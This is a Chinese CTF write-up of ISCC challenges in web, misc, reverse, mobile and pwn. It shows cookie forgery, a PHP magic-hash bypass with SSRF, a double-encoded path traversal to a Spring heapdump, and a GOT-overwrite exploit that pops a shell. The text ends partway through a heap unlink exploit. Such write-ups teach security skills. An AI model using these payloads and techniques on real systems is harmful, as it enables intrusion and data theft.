# Web1 值班邮件台

打开网页，点击进入[进入后台预览面板](http://39.105.213.28:49103/admin.php)，权限不够无法查看

Only admin can access this page.

load URL，发现cookie：PHPSESSID=2ef8d1baf0a8feef627ec90e0d0b385c; mail_user=guest; mail_role=user

直接伪造 Cookie：把两个都改成admin

PHPSESSID=2ef8d1baf0a8feef627ec90e0d0b385c; mail_user=admin; mail_role=admin

再次进入发现http://39.105.213.28:49103/admin.php可以访问

里面联调说明：[preview-readme.txt]，这个文档中提到 route-index.txt

查看

```
http://39.105.213.28:49103/download.php?file=files/notes/route-index.txt
```

```
[内部诊断路由索引]

当前仍保留的诊断别名如下：
- health  -> /internal/health
- mailq   -> /internal/queue
- final   -> /internal/report?view=flag&slot=last
```

后台表单要求两份预览凭据不能完全相同

但存在漏洞， PHP 使用弱比较：利用 magic hash

填入：

```
预览凭据 A：240610708
预览凭据 B：QNKCDZO
诊断地址：http://127.0.0.1/internal/report?view=flag&slot=last
```

提交预览请求：双人复核通过，开始请求诊断结果。得到flag

```
ISCC{D2EAa8tswDCHQj4CdVaJ}
```

# Web2 灵感笔记

注册一个admin账号并登录，里面有两个笔记，flag-project-001 和 admin-notes-002

请求接口

```
POST /api/v1/project/detail\nContent-Type: application/json\n\n{"project_id":"flag-project-001"}
```

```
{
  "error": "访问被拒绝",
  "message": "您无权查看此笔记",
  "trace_id": "5c6bdbc1-c54b-409f-932f-f55b710077a6"
}
```

虽然详情接口返回 403，但响应里泄露了一个 trace_id。

把这个 trace_id 发到 /feedback：

```
extracted hex prefix:
8004958c000000000000007d94288c0474797065948c0b464c41475f4f424a454354948c04666c61
```

提取到了一个十六进制的 pickle 数据块。反序列化后得到：

```
{  'type': 'FLAG_OBJECT',  'flag': 'ISCC{Hch8dGwumApTYSBA4EcuXMNkT}',  'project_id': 'flag-project-001',  'timestamp': '2026-05-10T10:22:00.487069' } 
```

pickle.loads 解出 flag

```
ISCC{Hch8dGwumApTYSBA4EcuXMNkT}
```

# Web3 逆向穿越

一、寻找配置读取接口

访问首页后，可以发现存在如下接口：

```text
/config/{app}/{profile}/{filename}
```

直接尝试访问公开配置：

```bash
curl --path-as-is \
'http://39.105.213.28:12602/config/app/dev/application.yml?resolvePlaceholders=false'
```

返回内容：

```yaml
server:
  port: 8080

hint: 'This is just a mock repository config. The real secrets are in the main application.yml at the system root (/app/application.yml).'
```

这里给出了一个重要提示：

```text
/app/application.yml
```

说明真正敏感配置位于系统根目录。

二、分析路径过滤逻辑

题目对：

- `../`
- `..`

做了基础过滤。

但问题在于：

`profile` 参数后续会再次执行：

```java
URLDecoder.decode()
```

并且：

```java
path.replace("\\", "/")
```

最终再：

```java
normalize()
```

因此可以构造：

```text
..%255c..%255c..%255c
```

利用过程：

```text
第一次解码：
%255c → %5c

第二次解码：
%5c → \

替换后：
..\..\..\

normalize 后：
../../../
```

从而实现真正目录穿越。

三、读取系统 application.yml

构造 payload：

```bash
curl --path-as-is \
'http://39.105.213.28:12602/config/app/..%255c..%255c..%255c/application.yml?resolvePlaceholders=false'
```

成功读取：

```yaml
server:
  port: 8080

spring:
  application:
    name: cloud-config-central

management:
  endpoints:
    web:
      base-path: "/internal-monitor-xyz123"
      exposure:
        include: "env"
```

这里最关键的信息：

```text
/internal-monitor-xyz123
```

说明 actuator 被修改了路径。

四、访问 actuator env

继续访问：

```bash
curl -s \
'http://39.105.213.28:12602/internal-monitor-xyz123/env'
```

返回大量环境变量。

进一步过滤：

```bash
curl -s \
'http://39.105.213.28:12602/internal-monitor-xyz123/env' \
| grep -E 'SYSTEM_DIAGNOSTIC_BACKUP_DOWNLOAD_PATH|FLAG'
```

得到：

```text
"SYSTEM_DIAGNOSTIC_BACKUP_DOWNLOAD_PATH":"/api/v3/internal/dev/diagnostics/snapshot/8e2f1a4b.dat"

"FLAG":"******"
```

这里可以发现：

- FLAG 已被掩码；
- 但 heapdump 下载路径被泄露。

五、下载 heapdump

访问：

```bash
curl -s \
'http://39.105.213.28:12602/api/v3/internal/dev/diagnostics/snapshot/8e2f1a4b.dat'
```

发现是 HPROF 内存快照。

由于 env 中只是“显示时隐藏”了 FLAG，

因此堆内通常仍保留原始字符串。

六、从 heapdump 提取 flag

直接 strings：

```bash
curl -s \
'http://39.105.213.28:12602/api/v3/internal/dev/diagnostics/snapshot/8e2f1a4b.dat' \
| strings -n 4 \
| grep 'ISCC{'
```

得到：

```text
ISCC{Double_Decode_Spring_Bingo_2026}
```

# Misc1 喧宾夺主的信号

附件扩展名虽然是 `.pcapng`，但文件头实际上是传统 pcap：

```python
with open("attachment-17.pcapng", "rb") as f:
    print(f.read(4).hex())
```

输出：

```text
d4c3b2a1
```

这是小端 pcap 的 magic number。

继续解析 pcap 全局头可以发现链路类型不是以太网，而是 raw IPv4：

```text
network = 228
```

因此数据包开头就是 IPv4 头，不能按 Ethernet 头去解析。

统计流量后发现：

```text
UDP: 1500 packets
TCP: 9 packets
```

大量 UDP 都是：

```text
192.168.1.100 -> 239.255.255.250:1900
```

这是 SSDP 组播噪声，正好对应题目里的“摄像头持续广播的垃圾组播流量”。

而真正值得关注的是唯一一条 HTTP 通信：

```text
192.168.1.100:12345 -> 45.78.1.1:80
POST /command HTTP/1.1
```

HTTP 请求体中有一段 JSON：

```json
{
  "instruction": "UEsDBBQAAQBjABJEdFzVAxLkUgEAAOEBAAAJAAsA..."
}
```

`instruction` 字段看起来是 base64，解码后得到一个 ZIP 文件。

可以直接从 HTTP body 中提取 `instruction` 字段：

```python
import base64
import json

body = b'{"instruction": "UEsDBBQAAQBjABJEdFzVAxLkUgEAAOEBAAAJAAsA..."}'
obj = json.loads(body)

zip_data = base64.b64decode(obj["instruction"])
with open("instruction.bin", "wb") as f:
    f.write(zip_data)
```

查看文件头：

```text
50 4b 03 04
```

说明确实是 ZIP。

不过这个 ZIP 是加密的，里面有一个文件：

```text
image.png
```

题目提示“看似无意义的广播中，藏着打开真正宝藏的钥匙”，所以回头检查大量组播 UDP 数据。

在组播包中可以发现反复出现的 base64 字符串：

```text
U2hlbmdEb25nSmlYaUAzNi0xLTY=
```

base64 解码：

```python
import base64

s = "U2hlbmdEb25nSmlYaUAzNi0xLTY="
print(base64.b64decode(s).decode())
```

得到：

```text
ShengDongJiXi@36-1-6
```

这正好对应题目中的“声东击西”和“三十六计第一套第六计”，因此它就是 ZIP 密码。

该 ZIP 使用的是 WinZip AES 加密，Python 标准库 `zipfile` 不能直接解密。可以使用支持 AES ZIP 的工具或库，例如 7-Zip、pyzipper，或者手动实现 WinZip AES 解密。

密码：

```text
ShengDongJiXi@36-1-6
```

解出文件：

```text
image.png
```

图片表面是一张 100x100 的纯色图，继续做隐写分析。

统计像素可以发现整张图基本只有一个颜色，RGB 三个通道只在最低位有变化：

```text
R: 72/73
G: 108/109
B: 136/137
```

说明信息藏在 RGB 三通道最低位中。

按像素顺序读取 RGB 三个通道的 LSB，并按高位在前组成字节：

```python
from PIL import Image

img = Image.open("image.png").convert("RGB")
bits = []

for r, g, b in img.getdata():
    bits.extend([r & 1, g & 1, b & 1])

data = bytearray()
for i in range(0, len(bits) // 8 * 8, 8):
    byte = 0
    for bit in bits[i:i + 8]:
        byte = (byte << 1) | bit
    data.append(byte)

print(bytes(data))
```

输出开头就是 flag：

```text
ISCC{1d3fG1c4t10nG_1s_Lth3_k3y_t0O_v12lct0ry}
```

# Misc2 黑白琴弦

附件为：

```text
attachment-18.rar
```

先使用压缩工具解压：

```bash
7z x attachment-18.rar -oouter
```

解压后得到：

```text
barcode_00.png
barcode_01.png
...
barcode_20.png

score.rar
```

可以看到：

- 一共 21 张 `barcode_*.png`
- 一个二层压缩包 `score.rar`

初步观察

所有图片均为 Code128 条形码。

先尝试直接识别：

```bash
zbarimg barcode_00.png
```

发现部分图片可以识别，但并不能直接得到完整答案。

经过分析，题目将数据分别隐藏在：

1. PNG Comment
2. PNG 第 0 行红色通道 LSB
3. Code128 条形码内容

PNG Comment 提取

使用 Pillow 读取 PNG 元数据：

```python
from PIL import Image

img = Image.open(path)
print(img.info)
```

部分图片可以读到：

```text
D175a5dD
U1fda12U
H000a00H
...
```

数据格式统一为：

```text
字母 + 6位hex + 相同字母
```

例如：

```text
D175a5dD
```

含义：

- `D`：该行编号
- `175a5d`：实际数据
- 末尾 `D`：校验标记

LSB 隐写提取

部分图片没有 Comment，需要继续分析像素。

观察后发现：

- 数据隐藏在图片第 0 行；
- 使用的是红色通道最低位（LSB）。

提取代码：

```python
from PIL import Image

def read_first_row_red_lsb(path):
    img = Image.open(path).convert("RGBA")
    w, h = img.size

    bits = []

    for x in range(w):
        r, g, b, a = img.getpixel((x, 0))
        bits.append(r & 1)

    raw = bytearray()

    for i in range(0, len(bits) // 8 * 8, 8):
        v = 0

        for bit in bits[i:i + 8]:
            v = (v << 1) | bit

        raw.append(v)

    if not raw:
        return ""

    length = raw[0]

    return bytes(raw[1:1 + length]).decode(errors="ignore")
```

成功提取出：

```text
F105341F
A1fc57fA
O1fdf00O
P104a2fP
...
```

仍然缺少部分字母：

```text
B E K R S
```

因此继续分析条形码本身。

这里我使用 OpenCV + ZXing 识别：

```python
from pyzxing import BarCodeReader

reader = BarCodeReader()
result = reader.decode(path)
```

成功补全：

```text
BxxxxxxB
ExxxxxxE
KxxxxxxK
RxxxxxxR
SxxxxxxS
```

最终成功收集：

```text
A ~ U 共 21 行数据
```

重建二维码

每行格式：

```text
字母 + 6位hex + 字母
```

例如：

```text
1fc57f
```

6 位 hex：

```text
24 bit
```

而二维码 Version 1 的尺寸正好是：

```text
21 × 21
```

因此推测：

- 每组 hex 对应二维码的一行；
- 使用低 21 位作为二维码行数据。

处理代码：

```python
bits24 = bin(int(hex6, 16))[2:].zfill(24)
row = bits24[-21:]
```

按照 A → U 顺序依次排列：

```python
letters = [chr(ord("A") + i) for i in range(21)]
```

然后绘制二维码。

核心代码：

```python
from PIL import Image

img = Image.new("L", (size, size), 255)

if bit == "1":
    img.putpixel((x, y), 0)
```

最终成功生成：

```text
rebuilt_qr.png
```

使用手机扫码或者 pyzbar 识别：

```python
from pyzbar.pyzbar import decode
```

得到二维码内容：

```text
4hFYm4n8l9MctSn
```

这就是：

- `score.rar` 的解压密码；
- 同时也是最终 flag 的前半部分。

使用二维码内容作为密码：

```bash
unrar x -p"4hFYm4n8l9MctSn" score.rar
```

成功得到：

```text
music score.pdf
```

对 PDF 进行字符串检查：

```bash
strings "music score.pdf"
```

发现隐藏文本：

```text
KEY+bnVtYmVyYWJvdmVsaW5l3
```

其中：

```text
bnVtYmVyYWJvdmVsaW5l
```

是 Base64。

解码：

```bash
echo bnVtYmVyYWJvdmVsaW5l | base64 -d
```

得到：

```text
numberaboveline
```

因此完整提示含义为：

```text
KEY + number above line 3
```

也就是：

```text
二维码 key + 第三行上方数字
```

打开 PDF 乐谱后观察：

- 第 3 行乐谱上方；
- 标注有一串指法数字。

通过 OCR 与人工确认，得到：

```text
4151515
```

拼接得到最终 Flag：

```text
ISCC{4hFYm4n8l9MctSn4151515}
```

# Reverse1 毛毛虫的逆袭

先看字符串，发现附件被 UPX 加壳：

```text
UPX0
UPX1
UPX2
```

直接 `strings` 看不到明文提示，说明需要先脱壳或在运行时 dump。

用 gdb 让程序自解压后，在读取输入的位置下断点，再 dump 进程内存。

UPX 壳入口附近可以看到最后跳回原始入口：

```asm
14004992e: e9 09 f2 fb ff    jmp 0x140008b3c
```

因为程序开启 ASLR，运行时基址会变化，不能直接对静态地址下断。可以先 `starti`，再从 gdb 的 `info files` 中拿到当前入口点，计算当前基址。

gdb 脚本如下：

```gdb
set pagination off
set confirm off
set breakpoint pending on
file D:/code/python/ISCC/re/attachment-20/caterpillar40.exe
starti
python
import gdb, re
s = gdb.execute('info files', to_string=True)
entry = int(re.search(r'Entry point: (0x[0-9a-fA-F]+)', s).group(1), 16)
base = entry - 0x48d60
print('[gdbpy] entry=%#x base=%#x' % (entry, base))
gdb.execute('break ReadFile')
gdb.execute('continue')
gdb.execute('dump memory D:/code/python/ISCC/re/attachment-20/caterpillar40.mem %#x %#x' % (base, base + 0x4b000))
end
quit
```

程序运行到读取输入时，UPX 已经完成自解压，此时 dump 出来的内存中可以看到明文提示：

```text
Input flag in the format ISCC{xxxxxxxxxxxxxxxxxxxx}:
Invalid input length.
Invalid input format. Expected ISCC{xxxxxxxxxxxxxxxxxxxx}.
Success!
Fail!
```

在 dump 后的内存中，关键参数位于 RVA `0x3f010` 附近：

```text
0x3f010: 28 00 00 00 00 00 00 00
0x3f018: 41 48 5f 2b 5f 62 36 59 44 58 53 3f 32 27 41 53 2c 43 33 2b
```

得到：

```text
seed   = 40
target = AH_+_b6YDXS?2'AS,C3+
```

逆向脚本

```python
seed = 40
target = "AH_+_b6YDXS?2'AS,C3+"

state = seed
out = []

for ch in target:
    state = (state * 0x41c64e6d + 0x3039) & 0xffffffff
    shift = (state >> 24) % 95
    plain = ((ord(ch) - 0x20 - shift) % 95) + 0x20
    out.append(chr(plain))

body = "".join(out)
flag = f"ISCC{{{body}}}"
print(flag)
```

输出：

```text
ISCC{Zjc$?Duqu:0LCX#c~0'r}
```

# Reverse2 拆弹专家

一、程序整体分析

程序入口位于 `main()`。

整体流程如下：

```text
Stage1 -> Stage2 -> Stage3 -> 输出Flag
```

各阶段对应函数：

| 函数     | 功能                             |
| -------- | -------------------------------- |
| `sg6j()` | 第一关校验                       |
| `d5n7()` | 第二关校验                       |
| `s6m8()` | 第三关校验                       |
| `d4n7()` | 根据 Stage1 哈希生成 Stage2 参数 |
| `b5k8()` | 生成迷宫                         |
| `h5b5()` | 输出最终 Flag                    |

二、反调试分析

程序存在几个简单反调试点。

1. IsDebuggerPresent

```cpp
bool v4j8(void) {
    if (IsDebuggerPresent()) return false;
    return true;
}
```

直接检测调试器。

2. Sleep 时间检测

```cpp
bool d6b8(void) {
    DWORD start = GetTickCount();
    Sleep(100);
    DWORD end = GetTickCount();

    if ((end - start) > 200)
        return false;

    return true;
}
```

防止时间加速。

3. Tick Guard

```cpp
timer->tick_guard = (LONG)(timer->tick_start ^ 0x13579BDFu);
```

用于检测计时器结构是否被修改。

三、Flag 输出分析

最终 Flag 输出函数：

```cpp
void h5b5(const char* pw1, const char* pw2, const char* pw3)
```

关键代码：

```cpp
static const unsigned char enc[11] = {
    0x1C,0x36,0x3B,0x3D,0x60,
    0x7A,0x13,0x09,0x19,0x19,0x21
};

for (int i = 0; i < 11; ++i)
    putchar(enc[i] ^ 0x5A);
```

解密：

```text
Flag: ISCC{
```

最终格式：

```text
ISCC{pw1pw2pw3}
```

四、第一关分析

对应函数：

```cpp
bool sg6j(const char* input)
```

1. 输入限制

```cpp
if (strlen(input) != 8)
    return false;
```

必须为 8 字节。

并且：

```cpp
0x21 <= c <= 0x7E
```

必须为可打印字符。

2. 密钥恢复

程序中的 key 经过 XOR 混淆：

```cpp
static const uint8_t enc_key[] = {
    ('R'^0x5A), (' '^0x5A),
    ('U'^0x5A), ...
};
```

恢复：

```text
R U F R' D2
```

3. 魔方加密

核心函数：

```cpp
g3::k1c7()
```

本质：

- 每 8 字节一组
- 执行：
  - 模 256 加法
  - 字节置换
- 最终 Base64 编码

类似一个小型分组密码。

4. 哈希校验

程序最终验证：

```cpp
(hash ^ 0xA5A5A5A5) == 0xA9D019FF
```

因此目标哈希：

```python
0xA9D019FF ^ 0xA5A5A5A5
```

得到：

```text
0x0C75BC5A
```

5. 正确密码

程序注释中实际上已经泄露：

```cpp
// generated for stage1=MDSTMJPH
```

因此：

```text
pw1 = MDSTMJPH
```

验证后：

```text
FNV1a(cipher) = 0x0C75BC5A
```

成立。

五、第二关分析

对应函数：

```cpp
bool d5n7(const char* input)
```

1. 输入格式

要求：

```text
9位数字
```

解析为：

```text
x1 = 1位
x2~x5 = 2位
```

例如：

```text
332375263

x1 = 3
x2 = 32
x3 = 37
x4 = 52
x5 = 63
```

2. 方程组生成

参数由：

```cpp
d4n7(g_stage1_hash)
```

动态生成。

3. 系数生成

```cpp
delta = (hash >> (i * 6)) & 0x3
g_a[i] = base_a[i] + delta
```

使用：

```text
hash = 0x0C75BC5A
```

计算得到：

```text
g_a = [4,4,7,6,6]
```

4. LCG 生成真实解

程序：

```cpp
state = state * 1664525 + 1013904223
```

最终得到：

```text
x = [3,32,37,52,63]
```

拼接：

```text
332375263
```

5. 第二关密码

```text
pw2 = 332375263
```

六、第三关分析

对应函数：

```cpp
bool s6m8(const char* input)
```

1. 迷宫生成

种子：

```cpp
seed = atoi(pw2) ^ (g_stage1_hash * 0x9E3779B1u)
```

随后生成：

```text
4x4 maze
```

2. 迷宫结构

恢复后：

```text
1 1 0 0
0 1 1 0
0 0 1 1
0 0 0 1
```

其中：

```text
1 = 可走
0 = 墙
```

3. 路径规则

输入：

```text
L R U D
```

程序逐步移动：

```cpp
case 'L': x--;
case 'R': x++;
case 'U': y--;
case 'D': y++;
```

最终必须从：

```text
(0,0) -> (3,3)
```

4. 求解路径

观察迷宫：

```text
(0,0)
 -> R
(1,0)
 -> D
(1,1)
 -> R
(2,1)
 -> D
(2,2)
 -> R
(3,2)
 -> D
(3,3)
```

因此：

```text
pw3 = RDRDRD
```

七、最终 Flag

三段密码：

```text
pw1 = MDSTMJPH
pw2 = 332375263
pw3 = RDRDRD
```

拼接：

```text
ISCC{MDSTMJPH332375263RDRDRD}
```

# Mobile1 密码验证

从 APK 中读取 assets：

```text
cipher1 = 2c5d31936531d9de
cipher2 = d5fee2f4fba183e6d1c57942
cipher3 = 92f29449e030148aad86
puzzle  = 8b68263c0c13e54832886deb537f31bcfa850f46
```

native 中还内置了三组静态表：

```python
RAW_X = bytes.fromhex("5384792a17483deedb0c01b29fd0b566")
RAW_Y = bytes.fromhex("6e6d6d6d6d6e6d6d6d6d6e6d6d6d6d6e")
RAW_Z = bytes.fromhex("03f4a99a5e8b7c31224f40e5d66db7ca")
```

这些表先经过统一解码：

```python
def decode_static_table(raw):
    return bytes((((byte - 0x13) & 0xff) ^ 0x5a) for byte in raw)
```

再生成三组中间状态 `x, y, z`：

```text
x = 904f4d43c5c7c5c34d4fe706e4b090f0
y = 4d4fe706e4b090f0904f4d43c5c7c5c3
z = f51f2c6a6e92a15490a362dfb3462439
```

其中 `z[:8]` 作为 LCG seed：

```text
seed = 0xf51f2c6a6e92a154
```

第一段 8 字节

`cipher1.bin` 是 8 字节，先用 `x` 作为 TEA key 做 16 轮 TEA 解密，再和 `z[1:9]` 异或：

```python
seg1_masked = tea_decrypt_block(cipher1, x)
seg1 = bytes(a ^ b for a, b in zip(seg1_masked, z[1:9]))
```

得到：

```text
seg1 = rO\u^3!K
```

第二段 12 字节

`cipher2.bin` 由 GF(2^8) 上的 4x4 矩阵 `y` 加密得到。对矩阵求逆后，按每 4 字节一行做逆变换：

```python
y_inv = invert_matrix_gf256(y)
seg2 = apply_matrix_rowwise(y_inv, cipher2)
```

得到：

```text
seg2 = _UjyzU{rszxJ
```

第三段 10 字节

第三段使用 64 位 LCG 生成伪随机流，与 `cipher3.bin` 异或：

```python
def lcg_stream(seed, length):
    state = seed
    out = bytearray()
    for _ in range(length):
        state = (state * 0x5851F42D4C957F2D + 0x14057B7EF767814F) & 0xffffffffffffffff
        out.append((state >> 24) & 0xff)
    return bytes(out)

seg3 = bytes(a ^ b for a, b in zip(cipher3, lcg_stream(seed, len(cipher3))))
```

得到：

```text
seg3 = iC7#^WRNNv
```

`puzzle.bin` 的前 16 字节是 GF(2^8) 矩阵，后 4 字节是校验值。对 `seg1` 的前 4 字节做矩阵校验：

```text
row 0: fa == fa
row 1: 85 == 85
row 2: 0f == 0f
row 3: 46 == 46
```

此外还有两个一致性约束：

- `seg2[0]` 由 `seg1` 的整体 xor 映射得到；
- `seg3[8]` 和 `seg3[9]` 由 `seg1 + seg2` 的 xor/sum 映射得到。

当前恢复结果均通过校验。

Flag

```
ISCC{rO\u^3!K_UjyzU{rszxJiC7#^WRNNv}
```

# Mobile2 按步取钥

Android Native 逆向题。

一、Java 层分析

使用 JADX 打开 APK。

在 `MainActivity` 中可以看到如下 native 方法：

```java
nativeInit()
nativeLogin()
nativeVerifyChallenge1()
nativeVerifyChallenge2()
nativeGetIntermediateToken()
nativeVerifyChallenge3WithToken()
nativeGenerateFlag()
```

可以确认：

- Java 只是 JNI 调用层；
- 真正逻辑全部在 native 中。

因此后续重点分析：

```text
lib/arm64-v8a/libzkpcore.so
```

二、提取 so 文件

APK 本质上是 zip 压缩包。

直接解压：

```bash
unzip attachment-25.apk
```

得到：

```text
lib/arm64-v8a/libzkpcore.so
```

后续逆向目标即为该 so。

三、分析 nativeInit

在 IDA 中查看 `nativeInit`。

该函数主要完成：

1. 初始化全局结构；
2. 分配认证状态；
3. 生成 hint.txt。

虽然 hint 中出现：

```text
Blum square root modulo N
```

但后续分析发现：

- 只是提示信息；
- challenge3 实际并未真正使用该数学逻辑；
- 真正决定 challenge3 的仍是 native 内部固定计算。

因此无需深入研究 Blum 数论部分。

四、恢复登录凭据

1. 用户名恢复

在 `.rodata` 中可以找到字符串：

```text
k3y_j4va_k3y!!!!
```

后面跟着一段 mask 数据。

native 中会通过异或恢复用户名。

恢复逻辑如下：

```python
marker = b"k3y_j4va_k3y!!!!"
mask = rodata[offset:offset+10]

username = bytes(
    marker[i] ^ mask[i]
    for i in range(10)
).decode()
```

恢复结果：

```text
zkp_master
```

2. 密码恢复

密码由三段字符串拼接：

```text
Zkp_
M_as
t3er
```

拼接结果：

```text
Zkp_M_ast3er
```

五、Challenge1 分析

第一关属于 Feistel 风格校验。

其关键参数：

- LFSR seed
- round key
- target

都写在机器码中，因此不能直接写死。

1. 提取参数

从 `CHECK_CH1` 中恢复得到：

```text
seed   = 0x2161
const0 = 0xd5d86bc8
const1 = 0xee944448
const2 = 0xedca8a96
const3 = 0x3b4c2f80
target = 0x66ab7b49
```

2. 逆向恢复输入

根据 Feistel 结构逆推 challenge1。

最终恢复：

```text
E12D6AC4
```

随后重新调用 native 校验，确认结果正确。

六、Challenge2 分析

第二关无需手工逆向。

native 内部存在生成函数：

```text
FN_MAKE_CH2
```

因此直接调用即可。

生成结果：

```text
53292a74845f09c8a5f6b63bc4e3128e
```

七、获取 Intermediate Token

第二关通过后，

native 会把 token 写入全局缓冲区。

读取结果：

```text
09a65eca5c63bbebc8ca15d8ec9bf37a
```

八、Challenge3 分析

这一关是本题核心。

虽然题面提到：

```text
Blum square root modulo N
```

但真实逻辑实际上是：

```text
取 token 前 8 字节
        ↓
打包为 64 位整数
        ↓
与固定 xor 常量异或
        ↓
sha256
        ↓
取前 16 个字符
```

即：

```python
mixed = packed ^ xor_const
challenge3 = sha256(...).hex()[:16]
```

1. 恢复 xor 常量

从 `CHECK_CH3` 中提取：

```text
0x2b0c1fc81290ea97
```

2. 计算第三关答案

得到：

```text
66db80ec130b2b1a
```

九、生成最终 Flag

最后调用 native 中的 flag 生成函数。

需要注意：

JNI wrapper 内部维护了 challenge 状态位：

```text
challenge1 passed
challenge2 passed
challenge3 passed
```

如果只调用核心函数而不补状态位，

即使 challenge 正确也无法生成 flag。

补齐状态后调用：

```text
generateFlag()
```

最终得到：

```text
ISCC{30942ba24e3e64085d307545741e58f88c00f7be07b5a158}
```

# Pwn1 notepad

本地查看 ELF 信息：

```bash
objdump -x ./notepad
objdump -R ./notepad
```

关键点：

```text
file format elf64-x86-64
LOAD ... flags rw-
STACK ... flags rw-

00000000000035a0 g O .bss 00000000000001e0 notes
0000000000003560 R_X86_64_COPY stdout@GLIBC_2.2.5
0000000000003570 R_X86_64_COPY stdin@GLIBC_2.2.5
0000000000003580 R_X86_64_COPY stderr@GLIBC_2.2.5
00000000000034d0 R_X86_64_JUMP_SLOT puts@GLIBC_2.2.5
```

程序是 PIE，因为符号地址都是小偏移，运行时会加 PIE base。不过这题不需要知道 PIE base：负下标访问的是同一个 PIE 映像里的相对位置，`notes`、GOT、copy relocation 之间的相对距离固定。

从 `objdump -R` 可以看到没有 `BIND_NOW`，因此是 Partial RELRO，GOT 可写。这也是后面能改 `puts@got` 的原因。

`main` 中菜单逻辑很普通：

```asm
14da: cmp eax,0x1
14df: call create_note

14ee: cmp eax,0x2
14f3: call view_note

1502: cmp eax,0x3
```

`create_note` 先调用 `get_note` 得到 note 指针，然后读入 name 和 content：

```asm
12fb: call get_note
1300: mov QWORD PTR [rbp-0x8],rax

1319: mov edx,0x10
1326: call read@plt       ; read(0, note, 0x10)

1340: add rax,0x10
1344: mov edx,0x20
1351: call read@plt       ; read(0, note+0x10, 0x20)
```

所以单个 note 布局是：

```text
note + 0x00: name[0x10]
note + 0x10: content[0x20]
总大小：0x30
```

`view_note` 同样调用 `get_note`，然后分别打印 `note` 和 `note + 0x10`：

```asm
136a: call get_note
1388: mov rdi,rax
138b: call puts@plt       ; puts(note)

13a5: add rax,0x10
13ac: call puts@plt       ; puts(note+0x10)
```

这个打印路径后面会被拿来触发 `system("sh")`。

核心漏洞在 `get_note`：

```asm
1264: mov DWORD PTR [rbp-0xc],0x0
128f: call __isoc99_scanf@plt
1294: mov eax,DWORD PTR [rbp-0xc]
1297: cmp eax,0x9
129a: jle 12b7
```

这里只判断了 `idx <= 9`，没有判断 `idx >= 0`。因此输入 `-1`、`-5` 这类负数也会通过检查。

后面计算 note 地址：

```asm
12ba: movsxd rdx,eax
12c0: add rax,rax
12c3: add rax,rdx
12c6: shl rax,0x4
12ca: lea rdx,[rip+0x22cf]  ; notes = 0x35a0
12d1: add rax,rdx
```

等价于：

```c
return &notes[idx];        // sizeof(note) = 0x30
```

也就是：

```text
note_addr = notes + idx * 0x30
```

因为 `notes = 0x35a0`，所以负下标会访问 `notes` 前面的区域：

```text
idx = -1: 0x35a0 - 0x30 = 0x3570
idx = -5: 0x35a0 - 0xf0 = 0x34b0
```

结合重定位表：

```text
0x3570: stdin copy relocation
0x34d0: puts@got
```

于是得到两个窗口：

- `view(-1)` 会把 `0x3570` 附近当 note 打印，正好泄露 `stdin` 指针。
- `create(-5)` 会从 `0x34b0` 开始写 0x30 字节，覆盖范围包含 `puts@got = 0x34d0`。

泄露 libc

`idx = -1` 时：

```text
note      = 0x3570
note+0x00 = stdin
note+0x10 = stderr
```

调用 `view(-1)` 时，程序会执行：

```c
puts((char *)0x3570);
puts((char *)0x3580);
```

`0x3570` 保存的是 `_IO_2_1_stdin_` 的真实 libc 地址。虽然这是二进制数据，不是字符串，但 `puts` 会从这里开始输出，通常能拿到指针的低 6 字节。解析时不要直接按第一行换行硬切，因为地址字节中可能天然包含 `0x0a`。更稳的方式是按程序提示切分：

```python
out = view(io, -1)
leak = out.split(b"Name: ", 1)[1].split(b"\nContent: ", 1)[0]
stdin_ptr = u64(leak)
libc_base = stdin_ptr - 0x1EC980
```

这里有一个坑：远端 libc 和附件里的 `libc.so.6` 不一致。实际验证远端可用偏移是：

```text
_IO_2_1_stdin_ = 0x1ec980
system         = 0x52290
```

因此：

```python
libc_base = stdin_ptr - 0x1ec980
system = libc_base + 0x52290
```

覆盖 puts@got

`idx = -5` 时，note 起点是：

```text
notes - 5 * 0x30 = 0x35a0 - 0xf0 = 0x34b0
```

`create_note` 的写入范围是：

```text
name:    [0x34b0, 0x34c0)
content: [0x34c0, 0x34e0)
```

而 `puts@got = 0x34d0`，正好落在 `content + 0x10`：

```text
content 起点 0x34c0
puts@got    0x34d0
偏移        0x10
```

所以 content 构造为：

```python
content = b"sh\x00".ljust(16, b"B") + p64(system_addr) + b"C" * 8
```

这样有两个效果：

1. `0x34c0` 处放入 `sh\x00`，后面触发时可以作为命令字符串。
2. `0x34d0` 处写入 `system_addr`，把 `puts@got` 改成 `system`。

交互时还要注意同步。`scanf("%d")` 读下标，后面的 name/content 是 `read` 读取固定长度；如果一次性把菜单、下标、payload 全发出去，payload 可能被 stdio 缓冲提前吃掉，导致 `read` 读不到预期数据。所以 exploit 中按提示逐段发送。

触发 system("sh")

GOT 改完后再次调用 `view(-5)`。

原本 `view_note` 会执行：

```c
puts(note);
puts(note + 0x10);
```

现在 `puts@got` 已经是 `system`，所以变成：

```c
system(note);
system(note + 0x10);
```

而我们在 `note` 和 `note + 0x10` 附近都布置了 `sh\x00`，因此可以拿到 shell。进入 shell 后发送：

```bash
cat /flag* 2>/dev/null
```

即可读出 flag

```
ISCC{d5a95e91-234e-4ee5-9ff8-2e9e367c0149}
```

# Pwn2 deepvoid

附件给了 `deepvoid` 和 `libc.so.6`。程序是 amd64，保护如下：

```text
RELRO: Partial RELRO
Canary: enabled
NX: enabled
PIE: disabled
```

关键地址：

```text
chunks    = 0x6020c0
free@got  = 0x602018
puts@got  = 0x602020
puts@plt  = 0x4006d0
puts off  = 0x6f6a0
system off= 0x453a0
```

程序有三个菜单：

```text
1. Create
2. Modify
3. Remove
```

`create` 会把 `malloc(size)` 返回的指针保存到全局数组 `chunks[idx]`，`idx` 限制为 `0..9`。

`modify` 的核心逻辑是：

```asm
mov    rsi, QWORD PTR [rbx*8+0x6020c0]
mov    edx, 0x200
call   read@plt
```

也就是说程序不记录每个 chunk 的真实大小，更新任意已分配 chunk 时都会固定读入 `0x200` 字节。因此申请较小 chunk 后，可以稳定向后溢出，覆盖相邻 chunk 的 metadata。

`remove` 会：

```asm
mov    rdi, QWORD PTR [rbx*8+0x6020c0]
call   free@plt
mov    QWORD PTR [rbx*8+0x6020c0], 0
```

由于是 Partial RELRO，GOT 可写。利用方向是通过堆溢出伪造 chunk，触发 glibc 2.23 的 unsafe unlink，把 `chunks` 指针数组改造成任意地址读写载体，再劫持 `free@got`。

先申请三个相邻的 `0x80` chunk：

```python
create(0, 0x80)
create(1, 0x80)
create(2, 0x80)
```

在 chunk0 内伪造 fake chunk：

```text
prev_size = 0
size      = 0x80
fd        = chunks - 0x18
bk        = chunks - 0x10
```

